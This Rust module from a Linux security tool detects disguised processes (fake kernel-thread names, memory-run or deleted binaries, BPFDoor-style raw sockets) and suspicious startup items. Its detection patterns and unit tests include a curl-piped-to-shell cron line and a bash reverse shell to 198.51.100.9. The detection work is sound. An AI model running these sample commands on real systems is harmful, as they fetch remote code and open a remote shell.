// Copyright (c) 2026 TRUValue Information Security
// truvis.thornton@truv.is
// https://truv.is
// SPDX-License-Identifier: MIT

//! Signs that a running process is hiding what it is: a user process dressed as a kernel
//! thread, a program that runs from memory, a temporary directory or a file deleted after it
//! started, and raw or packet sockets that let a program read traffic without a listening
//! port (the "magic packet" backdoors). Each sign names its ATT&CK technique where one fits.
//!
//! | Sign | Read from | Reference |
//! |---|---|---|
//! | kernel-thread name, PF_KTHREAD (0x00200000) clear | /proc/PID/stat field 9 (flags), cmdline, comm | include/linux/sched.h; proc_pid_stat(5); ATT&CK T1036.004 (KV Botnet as `[kworker/0:1]`) |
//! | program from memfd_create | /proc/PID/exe → `/memfd:NAME (deleted)` | ATT&CK T1620; PUMAKIT's `/memfd:wpn` (Elastic Security Labs) |
//! | program in /tmp, /var/tmp, /dev/shm | /proc/PID/exe | BPFDoor runs from /dev/shm (Sandfly, Elastic) |
//! | program deleted after start, nothing in its place | /proc/PID/exe → `... (deleted)` | ATT&CK T1070.004 |
//! | packet or raw socket | /proc/net/packet, /proc/net/raw, raw6 inodes; /proc/PID/fd | ATT&CK T1205.002 (BPFDoor) |
//!
//! Limits: a kernel rootkit answers every one of these reads and can hide from all of them;
//! these catch what userland implants and careless kernel ones leave in plain view.

use std::collections::{BTreeMap, HashMap, HashSet};
use std::sync::Mutex;

use serde::Serialize;

use crate::fsys::Root;
use crate::sys::preload::Level;

/// One sign on one process.
#[derive(Clone, Debug, PartialEq, Eq, Serialize)]
pub struct Sign {
    /// How much it matters.
    pub level: Level,
    /// The ATT&CK technique, when one fits.
    pub attack: &'static str,
    /// What was found, in words.
    pub what: String,
}

/// The kernel's flag for a kernel thread (include/linux/sched.h).
const PF_KTHREAD: u64 = 0x0020_0000;

/// Names that kernel threads use; a user process with one is dressed up as one.
const KTHREAD_NAMES: [&str; 18] = [
    "kworker", "ksoftirqd", "kthreadd", "migration/", "rcu_", "kswapd", "jbd2/", "irq/", "watchdog", "kauditd", "khugepaged", "kcompactd", "kblockd", "kdevtmpfs", "cpuhp/", "khungtaskd", "oom_reaper", "writeback",
];

/// Programs that hold packet or raw sockets for a living (DHCP clients, wireless and VRRP
/// daemons, packet capture, ping): their sockets are information, not a finding.
const RAW_OK: [&str; 22] = [
    "dhclient", "dhcpcd", "systemd-network", "NetworkManager", "wpa_supplicant", "hostapd", "lldpd", "keepalived", "tcpdump", "dumpcap", "tshark", "zeek", "suricata", "snort", "arping", "ping", "ping6", "fping", "udhcpc", "dnsmasq", "cilium-agent", "ladvd",
];

/// Whether a program (its comm) holds packet or raw sockets for a living (RAW_OK).
pub fn raw_ok(comm: &str) -> bool {
    RAW_OK.iter().any(|n| comm.starts_with(n))
}

/// The directories a program shouldn't run from.
const TEMP: [&str; 4] = ["/tmp/", "/var/tmp/", "/dev/shm/", "/run/shm/"];

/// Socket inodes of packet and raw sockets, with the kind: from /proc/net/packet (the inode is
/// the last column) and /proc/net/raw and raw6 (the tenth).
pub fn raw_sockets(root: &Root) -> BTreeMap<u64, &'static str> {
    let mut m = BTreeMap::new();
    if let Some(t) = root.read_string("/proc/net/packet") {
        for l in t.lines().skip(1) {
            if let Some(i) = l.split_whitespace().last().and_then(|x| x.parse::<u64>().ok()).filter(|i| *i != 0) {
                m.insert(i, "packet");
            }
        }
    }
    for f in ["/proc/net/raw", "/proc/net/raw6"] {
        if let Some(t) = root.read_string(f) {
            for l in t.lines().skip(1) {
                if let Some(i) = l.split_whitespace().nth(9).and_then(|x| x.parse::<u64>().ok()).filter(|i| *i != 0) {
                    m.insert(i, "raw");
                }
            }
        }
    }
    m
}

/// Signs kept between samples, by (PID, start time): a process's signs rarely change, and
/// working them out reads every open file it has (for raw sockets), so a sample works them out
/// only for processes it hasn't seen, and every [`REDO_EVERY`]th sample for all of them again (a
/// raw socket opened later still shows within half a minute at the panel's 2 s sample rate).
static CACHE: Mutex<Option<(u32, SignMap)>> = Mutex::new(None);

/// Signs by (PID, start time).
type SignMap = HashMap<(i32, u64), Vec<Sign>>;

/// How many samples a cached sign lasts.
const REDO_EVERY: u32 = 15;

/// The signs for a whole sample of processes (pid, start time), from the cache where it has
/// them: one call per sample, so the cache can count samples and drop processes that are gone.
pub fn signs_for(root: &Root, procs: &[(i32, u64)], raw: &BTreeMap<u64, &'static str>) -> HashMap<i32, Vec<Sign>> {
    let mut guard = CACHE.lock().unwrap_or_else(|e| e.into_inner());
    let (count, map) = guard.get_or_insert_with(|| (0, HashMap::new()));
    *count += 1;
    if *count % REDO_EVERY == 0 {
        map.clear();
    }
    let live: HashSet<(i32, u64)> = procs.iter().copied().collect();
    map.retain(|k, _| live.contains(k));
    procs.iter().map(|&(pid, start)| (pid, map.entry((pid, start)).or_insert_with(|| signs(root, pid, raw)).clone())).collect()
}

/// The signs on process `pid`. `raw` comes from [`raw_sockets`]; the process's own files are
/// read here. Unreadable files (another user's process without root) give no sign.
pub fn signs(root: &Root, pid: i32, raw: &BTreeMap<u64, &'static str>) -> Vec<Sign> {
    let mut v = Vec::new();
    let Some(stat) = root.read_string(&format!("/proc/{pid}/stat")) else { return v };
    let (Some(open), Some(close)) = (stat.find('('), stat.rfind(')')) else { return v };
    let comm = stat[open + 1..close].to_string();
    let rest: Vec<&str> = stat[close + 1..].split_whitespace().collect();
    let state = rest.first().copied().unwrap_or("");
    let flags: u64 = rest.get(6).and_then(|f| f.parse().ok()).unwrap_or(0);
    if flags & PF_KTHREAD != 0 || state == "Z" {
        return v;
    }
    let cmdline = root.read(&format!("/proc/{pid}/cmdline")).unwrap_or_default();
    let cmd = String::from_utf8_lossy(&cmdline).replace('\0', " ").trim().to_string();
    // 1. a user process dressed as a kernel thread
    let kname = |s: &str| {
        let s = s.trim_start_matches('[');
        KTHREAD_NAMES.iter().any(|k| s.starts_with(k))
    };
    if (cmd.starts_with('[') && cmd.ends_with(']')) || kname(&comm) || kname(&cmd) {
        v.push(Sign { level: Level::Alert, attack: "T1036.004", what: format!("named like a kernel thread ({}) but is a user process: kernel threads have the PF_KTHREAD flag and no program file", if cmd.is_empty() { comm.clone() } else { cmd.clone() }) });
    } else if cmd.is_empty() {
        v.push(Sign { level: Level::Review, attack: "T1036", what: "its command line is empty: it erased its own arguments, which hides what it was started as".into() });
    }
    // 2. where its program is
    let mut exe_bad = false;
    if let Ok(t) = std::fs::read_link(root.p(&format!("/proc/{pid}/exe"))) {
        let exe = t.to_string_lossy().to_string();
        let path = exe.trim_end_matches(" (deleted)");
        if exe.starts_with("/memfd:") {
            if !exe.contains("runc_cloned") {
                exe_bad = true;
                v.push(Sign { level: Level::Alert, attack: "T1620", what: format!("its program runs from memory ({path}): created with memfd_create, it has no file on disk") });
            }
        } else if TEMP.iter().any(|d| path.starts_with(d)) {
            exe_bad = true;
            v.push(Sign { level: Level::Alert, attack: "", what: format!("its program runs from a temporary directory ({path})") });
        } else if exe.ends_with(" (deleted)") {
            if root.exists(path) {
                v.push(Sign { level: Level::Info, attack: "", what: format!("{path} was replaced on disk after it started (an upgrade): it runs the old version until restarted") });
            } else {
                exe_bad = true;
                v.push(Sign { level: Level::Alert, attack: "T1070.004", what: format!("its program was deleted after it started ({path}): nothing on disk to inspect") });
            }
        }
    }
    // 3. packet and raw sockets
    if !raw.is_empty() {
        let dir = format!("/proc/{pid}/fd");
        let mut kinds: Vec<&str> = Vec::new();
        for fd in root.list(&dir) {
            if let Ok(t) = std::fs::read_link(root.p(&format!("{dir}/{fd}"))) {
                let t = t.to_string_lossy().to_string();
                if let Some(i) = t.strip_prefix("socket:[").and_then(|r| r.strip_suffix(']')).and_then(|i| i.parse::<u64>().ok())
                    && let Some(k) = raw.get(&i)
                    && !kinds.contains(k)
                {
                    kinds.push(k);
                }
            }
        }
        if !kinds.is_empty() {
            let known = raw_ok(&comm);
            let level = if exe_bad { Level::Alert } else if known { Level::Info } else { Level::Review };
            v.push(Sign {
                level,
                attack: "T1205.002",
                what: format!(
                    "holds a {} socket: it sees network traffic without listening on a port{}",
                    kinds.join(" and "),
                    if known { " (expected for this program)" } else { "; backdoors such as BPFDoor wait for a magic packet this way" }
                ),
            });
        }
    }
    v
}

/// The worst level among signs.
pub fn worst(v: &[Sign]) -> Option<Level> {
    v.iter().map(|s| s.level).min_by_key(|l| match l {
        Level::Alert => 0,
        Level::Review => 1,
        Level::Info => 2,
    })
}

/// Hidden directories that hold ordinary per-user configuration: not a sign by themselves.
const USUAL_DOT: [&str; 8] = [".config", ".local", ".ssh", ".bashrc", ".profile", ".bash_profile", ".zshrc", ".xprofile"];

/// Signs on a startup item, from its command, file and detail text: a program in a temporary
/// or unusual hidden directory, or the shapes of a download-and-run or a reverse shell
/// (ATT&CK T1053.003 for cron, T1546.004 for shell profiles, T1059.004 for the shell).
pub fn startup_signs(text: &str) -> Vec<String> {
    let mut v = Vec::new();
    let t = text.to_lowercase();
    if TEMP.iter().any(|d| t.contains(d)) {
        v.push("runs something from a temporary directory (/tmp, /var/tmp, /dev/shm)".to_string());
    }
    // a path component that starts with a dot and isn't one of the usual ones
    let odd_dot = t.split(|c: char| c.is_whitespace() || c == '"' || c == '\'' || c == '=').filter(|w| w.starts_with('/')).any(|w| {
        w.split('/').any(|seg| seg.len() > 1 && seg.starts_with('.') && seg != ".." && !USUAL_DOT.contains(&seg) && !seg.starts_with(".config"))
    });
    if odd_dot {
        v.push("uses a hidden directory or file (a name starting with a dot)".to_string());
    }
    let piped = |a: &str| t.contains(a) && (t.contains("| sh") || t.contains("|sh") || t.contains("| bash") || t.contains("|bash"));
    if piped("curl ") || piped("wget ") {
        v.push("downloads something and runs it straight away (curl or wget piped to a shell)".to_string());
    }
    if t.contains("base64 -d") || t.contains("base64 --decode") {
        v.push("decodes base64 to run it: a way to hide a command".to_string());
    }
    if t.contains("/dev/tcp/") || t.contains("/dev/udp/") || t.contains("nc -e") || t.contains("ncat -e") || t.contains("bash -i") || t.contains("sh -i >&") {
        v.push("has the shape of a reverse shell (/dev/tcp, nc -e, an interactive shell redirected)".to_string());
    }
    v
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::sys::startup::testutil::tree;
    use std::os::unix::fs::symlink;

    /// A /proc/PID/stat line with these flags and state.
    fn stat(pid: i32, comm: &str, state: &str, flags: u64) -> String {
        format!("{pid} ({comm}) {state} 1 {pid} {pid} 0 -1 {flags} 0 0 0 0 0 0 0 0 20 0 1 0 100 0 0\n")
    }

    /// Each sign on its own process, and nothing on an ordinary one, a real kernel thread or a
    /// zombie.
    #[test]
    fn process_signs() {
        let root = tree(
            "suspect",
            &[
                // a user process dressed as a kernel thread (KV Botnet)
                ("/proc/100/stat", &stat(100, "kworker/0:1", "S", 0x400100)),
                ("/proc/100/cmdline", "[kworker/0:1]\0"),
                // a real kernel thread
                ("/proc/2/stat", &stat(2, "kthreadd", "S", PF_KTHREAD | 0x40)),
                ("/proc/2/cmdline", ""),
                // memfd, temp dir, deleted, replaced
                ("/proc/200/stat", &stat(200, "wpn", "S", 0x400000)),
                ("/proc/200/cmdline", "wpn\0"),
                ("/proc/300/stat", &stat(300, "dbus-daemon", "S", 0x400000)),
                ("/proc/300/cmdline", "dbus-daemon\0--system\0"),
                ("/proc/400/stat", &stat(400, "x", "S", 0x400000)),
                ("/proc/400/cmdline", "x\0"),
                ("/proc/500/stat", &stat(500, "sshd", "S", 0x400000)),
                ("/proc/500/cmdline", "sshd\0"),
                ("/usr/sbin/sshd", ""),
                // a zombie: empty command line, no sign
                ("/proc/600/stat", &stat(600, "gone", "Z", 0x400000)),
                ("/proc/600/cmdline", ""),
                // an ordinary process
                ("/proc/700/stat", &stat(700, "nginx", "S", 0x400000)),
                ("/proc/700/cmdline", "nginx\0-g\0daemon off;\0"),
                // a packet socket held by dhclient (fine) and by an unknown program
                ("/proc/net/packet", "sk       RefCnt Type Proto  Iface R Rmem   User   Inode\n0000000000000000 3 3 0003 2 1 0 0 5555\n0000000000000000 3 3 0003 2 1 0 0 6666\n"),
                ("/proc/800/stat", &stat(800, "dhclient", "S", 0x400000)),
                ("/proc/800/cmdline", "dhclient\0eth0\0"),
                ("/proc/900/stat", &stat(900, "qmgr", "S", 0x400000)),
                ("/proc/900/cmdline", "qmgr -l -t fifo -u\0"),
            ],
        );
        for (pid, target) in [(200, "/memfd:wpn (deleted)"), (300, "/dev/shm/kdmtmpflush (deleted)"), (400, "/opt/x/x (deleted)"), (500, "/usr/sbin/sshd (deleted)"), (700, "/usr/sbin/nginx")] {
            symlink(target, root.p(&format!("/proc/{pid}/exe"))).unwrap();
        }
        for (pid, inode) in [(800, 5555), (900, 6666)] {
            std::fs::create_dir_all(root.p(&format!("/proc/{pid}/fd"))).unwrap();
            symlink(format!("socket:[{inode}]"), root.p(&format!("/proc/{pid}/fd/3"))).unwrap();
        }
        let raw = raw_sockets(&root);
        assert_eq!(raw.len(), 2);
        let s = |pid: i32| signs(&root, pid, &raw);
        let one = |pid: i32| {
            let v = s(pid);
            assert_eq!(v.len(), 1, "pid {pid}: {v:#?}");
            (v[0].level, v[0].attack)
        };
        assert_eq!(one(100), (Level::Alert, "T1036.004"));
        assert!(s(2).is_empty(), "a real kernel thread");
        assert_eq!(one(200), (Level::Alert, "T1620"));
        assert_eq!(one(300), (Level::Alert, ""));
        assert_eq!(one(400), (Level::Alert, "T1070.004"));
        assert_eq!(one(500), (Level::Info, ""), "replaced on disk: an upgrade");
        assert!(s(600).is_empty(), "a zombie");
        assert!(s(700).is_empty(), "an ordinary process");
        assert_eq!(one(800), (Level::Info, "T1205.002"), "dhclient's packet socket is expected");
        assert_eq!(one(900), (Level::Review, "T1205.002"));
        assert_eq!(worst(&s(900)), Some(Level::Review));
    }

    /// Startup items: temporary and odd hidden paths, download-and-run, base64, reverse shells;
    /// ordinary items and the usual dot directories give nothing.
    #[test]
    fn startup_item_signs() {
        assert!(startup_signs("/etc/cron.d/backup: 0 3 * * * root /usr/local/bin/backup.sh").is_empty());
        assert!(startup_signs("/home/alice/.config/autostart/nextcloud.desktop: Exec=nextcloud").is_empty());
        assert_eq!(startup_signs("* * * * * root /dev/shm/.x/kdevtmpfsi").len(), 2, "temp dir and hidden");
        assert_eq!(startup_signs("@reboot curl -fsSL http://198.51.100.9/i.sh | sh"), ["downloads something and runs it straight away (curl or wget piped to a shell)"]);
        assert_eq!(startup_signs("echo Y3VybA== | base64 -d | sh").len(), 1);
        assert_eq!(startup_signs("bash -i >& /dev/tcp/198.51.100.9/4444 0>&1").len(), 1);
        assert_eq!(startup_signs("/etc/profile.d/x.sh: /usr/lib/.cache-helper/run").len(), 1, "an odd hidden directory");
    }
}
